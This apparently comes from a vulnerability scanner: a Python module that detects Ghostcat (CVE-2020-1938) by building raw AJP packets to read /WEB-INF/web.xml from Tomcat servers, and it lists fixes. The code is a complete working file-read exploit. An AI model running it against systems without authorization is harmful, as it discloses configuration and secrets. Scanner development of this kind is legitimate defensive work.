"""Ghostcat (CVE-2020-1938) 检测 POC

Tomcat AJP 协议文件包含/读取检测。
实现完整 AJP 二进制协议：CPing → ForwardRequest → 响应解析。
使用 asyncio 原生 TCP socket，不依赖外部库。
"""

import asyncio
import struct
from typing import Optional

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class GhostcatPOC(BasePOC):
    tags = ["tomcat", "java", "lfi"]
    name = "Ghostcat (CVE-2020-1938)"
    severity = SEVERITY_HIGH
    category = "文件包含"

    AJP_PORTS = [8009, 8010, 8081, 9009]
    # 默认尝试读取的敏感文件
    TARGET_FILES = ["/WEB-INF/web.xml", "/META-INF/context.xml"]

    # AJP 常量
    AJP_CPING = b"\x01"              # Type: CPing (1)
    AJP_CPONG = b"\x09"              # Type: CPong (9)
    AJP_FORWARD_REQUEST = b"\x02"    # Type: ForwardRequest (2)
    AJP_SEND_BODY_CHUNK = b"\x03"    # Type: SendBodyChunk (3)
    AJP_SEND_HEADERS = b"\x05"       # Type: SendHeaders (5)
    AJP_END_RESPONSE = b"\x06"       # Type: EndResponse (6)
    AJP_GET_BODY_CHUNK = b"\x06"     # Type: GetBodyChunk (6) — 复用值但不同语义

    # AJP 属性码
    AJP_ATTR_REQ_ATTRIBUTE = 0x0A
    AJP_ATTR_QUERY_STRING = 0x05
    AJP_ATTR_SERVLET_PATH = 0x04

    async def check(self) -> Optional[bool]:
        host = self.target.host

        for port in self.AJP_PORTS:
            # 1. CPing 探测确认 AJP 服务存活
            if not await self._ajp_cping(host, port):
                continue

            # 2. 尝试 ForwardRequest 读文件
            for target_file in self.TARGET_FILES:
                content = await self._ajp_read_file(host, port, target_file)
                if content and len(content) > 50:
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描",
                        name=self.name,
                        severity=self.severity,
                        target=f"{host}:{port}",
                        detail=f"通过 AJP 协议成功读取 {target_file}",
                        evidence=content[:800],
                        solution=(
                            "1. 升级 Tomcat 到 9.0.31+/8.5.51+/7.0.100+\n"
                            "2. 禁用 AJP 连接器或绑定到 127.0.0.1\n"
                            "3. 配置 AJP secret 属性（requiredSecret）\n"
                            "4. 使用防火墙阻断外部对 AJP 端口的访问"
                        ),
                    ))
                    return True

        return None

    # ─── AJP 协议实现 ───

    async def _ajp_cping(self, host: str, port: int) -> bool:
        """发送 CPing，期望收到 CPong"""
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=3
            )
        except Exception:
            return False

        try:
            # CPing 包：0x12 34 + 0x00 01 + 0x01
            writer.write(b"\x12\x34\x00\x01\x01")
            await writer.drain()

            data = await asyncio.wait_for(reader.read(16), timeout=3)
            # 期望 CPong: 0x41 42 + 0x00 01 + 0x09
            return len(data) >= 5 and data[4:5] == self.AJP_CPONG
        except Exception:
            return False
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    async def _ajp_read_file(self, host: str, port: int, target: str) -> Optional[str]:
        """通过 AJP ForwardRequest 读取目标文件"""
        try:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(host, port), timeout=3
            )
        except Exception:
            return None

        try:
            req_packet = self._build_forward_request(target)
            writer.write(req_packet)
            await writer.drain()

            chunks = []
            while True:
                data = await asyncio.wait_for(reader.read(8192), timeout=5)
                if not data:
                    break
                parsed = self._parse_response(data)
                if parsed:
                    chunks.append(parsed)
                # 简单结束条件：收到 EndResponse 或数据够长
                if b"\x06" in data or len(b"".join(chunks)) > 8192:
                    break

            body = b"".join(chunks).decode("utf-8", errors="replace")
            return body if body and ("<" in body or "context" in body.lower()) else None
        except Exception:
            return None
        finally:
            writer.close()
            try:
                await writer.wait_closed()
            except Exception:
                pass

    def _build_forward_request(self, target: str) -> bytes:
        """构造 AJP13 ForwardRequest 二进制包"""
        # method: GET = 2
        method_code = 2
        protocol = b"HTTP/1.1"
        req_uri = b"/"
        remote_addr = b"127.0.0.1"
        remote_host = b"localhost"
        server_name = b"localhost"
        server_port = 80
        is_ssl = 0

        # 构建 headers
        headers = [
            (b"host", b"localhost"),
            (b"accept", b"*/*"),
            (b"user-agent", b"Mozilla/5.0"),
        ]

        # 构建属性（利用 req_attribute 设置 javax.servlet.include.request_uri 等实现文件读取）
        attrs = [
            (self.AJP_ATTR_REQ_ATTRIBUTE, b"javax.servlet.include.request_uri", b"/"),
            (self.AJP_ATTR_REQ_ATTRIBUTE, b"javax.servlet.include.path_info", target.encode()),
            (self.AJP_ATTR_REQ_ATTRIBUTE, b"javax.servlet.include.servlet_path", b"/"),
        ]

        body = bytearray()
        body.append(method_code)
        body.extend(self._encode_string(protocol))
        body.extend(self._encode_string(req_uri))
        body.extend(self._encode_string(remote_addr))
        body.extend(self._encode_string(remote_host))
        body.extend(self._encode_string(server_name))
        body.extend(struct.pack(">H", server_port))
        body.append(is_ssl)

        # headers count
        body.extend(struct.pack(">H", len(headers)))
        for name, value in headers:
            body.extend(self._encode_string(name))
            body.extend(self._encode_string(value))

        # attributes
        for attr_code, name, value in attrs:
            body.append(attr_code)
            body.extend(self._encode_string(name))
            body.extend(self._encode_string(value))
        body.append(0xFF)  # 属性结束标记

        packet_body = bytes(body)
        prefix = b"\x12\x34" + struct.pack(">H", len(packet_body) + 1) + self.AJP_FORWARD_REQUEST
        return prefix + packet_body

    def _encode_string(self, s: bytes) -> bytes:
        """AJP 字符串编码：2字节长度 + UTF-8 数据 + 0x00 终止"""
        return struct.pack(">H", len(s) + 1) + s + b"\x00"

    def _parse_response(self, data: bytes) -> Optional[bytes]:
        """从 AJP 响应包中提取 body chunk"""
        # AJP 响应格式：0x41 42 + 2字节长度 + 1字节类型 + 数据
        pos = 0
        chunks = []
        while pos < len(data) - 4:
            if data[pos:pos + 2] != b"AB":
                pos += 1
                continue
            if pos + 4 >= len(data):
                break
            pkt_len = struct.unpack(">H", data[pos + 2:pos + 4])[0]
            if pos + 4 + pkt_len > len(data):
                break
            pkt_type = data[pos + 4]
            payload = data[pos + 5:pos + 4 + pkt_len]

            if pkt_type == 0x03:  # SendBodyChunk
                # payload 前 2 字节为长度
                if len(payload) >= 2:
                    chunk_len = struct.unpack(">H", payload[:2])[0]
                    chunks.append(payload[2:2 + chunk_len])
            elif pkt_type == 0x06:  # EndResponse
                break
            pos += 4 + pkt_len
        return b"".join(chunks) if chunks else None
